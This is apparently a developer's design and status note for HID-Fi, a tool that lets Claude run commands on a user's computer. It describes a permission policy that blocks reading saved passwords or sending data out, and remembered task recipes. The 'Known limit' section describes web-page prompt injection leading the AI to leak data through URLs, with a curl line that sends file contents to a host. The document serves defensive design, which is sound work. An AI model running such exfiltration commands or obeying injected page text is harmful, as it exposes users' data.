# The AI tab, next stage: one conversation, HID-Fi's own hands, tasks it remembers

Status: **being built** (2026-12-23), not released. Done on macOS and Linux: the policy (`hidfi-core/src/policy.rs`), the
live session (`hidfi-stream/src/task.rs`), the conversation in the AI tab, remembered tasks (`hidfi-stream/src/recipe.rs`),
the notices. "Play NBX", said or typed, runs the
remembered task with its blank filled (D-41). PowerShell has its own rules (D-42).
A sleeping computer is woken first (D-43). Not done: a whole conversation with the real Claude on Windows (the VM has no
Claude signed in), waking a real sleeping computer from a request (only modelled so far).

## What was wrong with Ask (D-27, D-28)

- Every step started a new `claude -p` and sent the whole story again; it saw the last 240 characters of each result.
- Whether a command was dangerous was the AI's own word plus a list of bad words, and every step could need a tap.
- Nothing told it that "I want to watch it" ends with the video on the screen.

## The three parts

**1. One live session, HID-Fi's hands only.** One Claude process per task, with a system prompt of about 1 KB and no
tool but HID-Fi's (`run`, `ask`, `recall`, `press`, `see`: D-44) over MCP. It keeps its memory of the task. It has no shell of its
own: "elevated permissions" for Claude are not needed and not given.

**2. HID-Fi decides what needs the person, from the command itself** (`policy.py`, 91 cases, from real commands):

| Kind | Examples | What happens |
|---|---|---|
| look | list, read, measure | runs at once |
| show | open a page or an app, volume, media | runs at once |
| change | write, install, settings | one yes for the task |
| danger | delete, end a program, admin rights, send data out | asked every time, the exact command shown |
| never | erase a disk, read saved passwords, switch protection off | refused |

An unknown program is never "only looks". Parts inside `$( )`, backticks, `xargs`, `find -exec`, `sh -c` are judged too.
After a task reads the web, its "change" is asked again: a yes given before does not cover what a page may have talked
the AI into.

**3. Remembered tasks (AUPT).** When a task worked, Claude is called once more to write a recipe: blanks with their
default, steps, and a check after each. HID-Fi runs it alone from then on. Commands look things up again each time, so
"the latest stream" is today's. Values travel as environment variables, never as command text. Every step goes through
the policy at every run. A failed check stops the recipe, and only then is Claude called, with what failed.

## Measured (this Mac, claude-sonnet-5-6, 2026-12-23)

Four requests, twice each, the same policy on both sides; "today" is the current loop re-created in Python.

| | Today | One session |
|---|---|---|
| Tokens sent, 8 runs | 184,320 | 62,406 (-66 %) |
| Cost at API prices | $0.385 | $0.128 (-67 %) |
| Commands put to the person | 32 (2 with "run read-only steps" on) | 0 |
| THE NBX's latest stream, average | 40 s | 16 s |

The speed gain is not universal: on "my wifi feels slow" both took about two minutes (they ran a speed test).

| The stream task, remembered | |
|---|---|
| Learning it, once | $0.026 |
| Each run | 1.1-1.3 s, no AI, no tokens |
| Another channel as the blank (NASA) | its newest stream, 1.2 s |
| A channel that does not exist | stops at the first check, opens nothing |
| A value made to break out of its quotes | does not run |

Limits: one task learned so far, macOS only, small numbers, and opening on the screen was held back in the test.

## Against computer use (measured 2026-12-23, this Mac, claude-sonnet-5-6)

`tools/ai_research/versus.py`: six requests, three rounds, the order of the two turned each round; what is right is checked by
the script. "Screen" is our own screenshot agent (`tools/agent/baseline_server.py`: pictures, clicks, typing through the board),
not a product of somebody else.

| 18 runs each | HID-Fi's AI tab | Screenshots, mouse, keyboard |
|---|---|---|
| Right | 18 | 18 |
| Time, average | 3.7 s | 9.9 s |
| Calls | 1.1 | 5.9 |
| Tokens sent | 5,018 | 27,612 (5.5 times) |
| Cost at API prices | $0.0062 | $0.0374 (6 times) |

What it does not show: all six can be done with a command - what only a screen can answer is not in it; six requests; one Mac;
one model. In the first two rounds HID-Fi answered "which app uses the most memory" wrongly both times and the screen agent
rightly: `ps` leaves out what is compressed. The check had taken any answer. Both are corrected; the table is from after.

## What others do (code read 2026-12-23)

- **NVIDIA NOCA** (Apache-2.0): up to 20 actions per call, tied to the screen state they were planned on; tools marked
  read-only in code; a task is "done" only with evidence for each requirement; asking the person is a typed result. It
  works on a separate machine, so it has no answer for a person's own files. Worth taking: evidence before "done".
- **AutoCua** (MIT): drives the person's own computer; notes per app; 40-50 KB of instructions for the Mac agent.
  No recipe replay seen in the files read. Worth taking: notes per app, loaded only when that app is in front.
- Replaying recorded agent runs is an existing research idea (see AI_CONTROL_RESEARCH.md, idea 10). Not claimed as new
  here: what may be is a recipe that re-checks itself and passes a permission policy on every run. A prior-art search
  comes before any such claim.

## Order of work

1. (done) The policy in Rust: zsh/bash, and Windows PowerShell 5.1 (`policy/powershell.rs`), compared with Windows' own parser.
2. (done) The live session in the Companion; steps, questions and answers on the dashboard; Stop at any moment.
3. (done) The dashboard: a conversation - what it is doing, one yes for the task, a question card to tap, type or speak into.
4. (done: save, name, change, run, forget from the dashboard) Remembered tasks. (done) "play NBX" picks the task and fills
   its blank: at once when said or typed, one tap when it comes from the phone's Shortcut (D-41). (done) A sleeping computer is woken first (D-43).
   (done) The hands `press` and `see` (D-44). (done) Remembering a task that needs keys (D-45). Next: clicking
   what `see` shows.
5. The same on Windows, measured in the VM. (done: the rules, remembered tasks without AI. Next: the conversation with Claude
   signed in; one PowerShell for a step and its check - each start costs seconds in the VM.)
6. (done) Notices redesigned.

## Any AI app through the same hands (D-48, built 2026-12-23)

`hidfi-stream/src/door.rs`, `task.rs` `guest`, the switch in the Companion, `companion/tests/door.py` with the real programs.
Tried with one real AI app, Claude Code as an outside client: it looked, was refused a change, said so. Not tried: Cursor,
Claude Desktop, a question put through elicitation by a real app, Windows and Linux outside CI.

## Known limit

The rules judge what a command does, not what an address carries. An AI misled by a page could put something it has read
into a web address (`https://.../?q=...`): that is "look" or "show". A command's own output put straight into an address
is asked about (`curl "https://x/?$(cat a)"`); text the AI already knows cannot be told from a search. Deleting, sending
with POST, and changes after reading the web still ask.
